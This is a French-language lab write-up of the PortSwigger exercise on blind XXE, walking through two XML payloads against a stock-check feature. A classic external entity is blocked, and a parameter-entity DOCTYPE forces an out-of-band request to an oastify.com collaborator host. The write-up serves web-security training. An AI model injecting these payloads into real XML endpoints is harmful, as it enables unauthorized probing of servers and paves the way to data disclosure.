---
icon: file-code
---

# XXE aveugle - entités de paramètres XML (OOB)

### Blind XXE with out-of-band interaction via XML parameter entities

{% embed url="https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities" %}

La fonctionnalité _Check stock_ du laboratoire analyse des entrées XML. Elle **n’affiche pas** les valeurs inattendues et **bloque** les entités externes XML classiques côté serveur.

**Objectif**\
Exploiter la vulnérabilité XXE en aveugle en forçant le parseur XML à effectuer une requête externe (DNS / HTTP) vers un service OOB (ex. Burp Collaborator / Oastify) en utilisant une **entité de paramètre**.

1\) Entité externe classique (bloquée)

Payload envoyé — une entité système référencée depuis un URL externe, puis appelée depuis `<productId>` :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "https://h4m66g65x80x7bwj3ueflms990fr3hr6.oastify.com">]>
<stockCheck>
  <productId>
    &myFile;
  </productId>
  <storeId>
    1
  </storeId>
  </stockCheck>
```

**Résultat observé :** le serveur renvoie l’erreur _"Entities are not allowed for security reasons"_ — la déclaration d’entités externes classiques est bloquée.

<figure><img src="../../.gitbook/assets/{5613B489-FDD2-4751-9492-545DC89FAD97}.png" alt=""><figcaption></figcaption></figure>

2\) Tentative avec entité de paramètre (approche OOB)

Pour contourner le blocage, on teste l’usage d’une **entité de paramètre** — la déclaration utilise `%` et injecte ensuite son contenu dans la DTD :

{% code overflow="wrap" %}
```xml
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://s70h9r9g0j38amzu65hqoxvkcbi36vuk.oastify.com"> %myFile;]>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{894A66A0-64BD-4859-8B93-FC91B2A90CEF}.png" alt=""><figcaption></figcaption></figure>
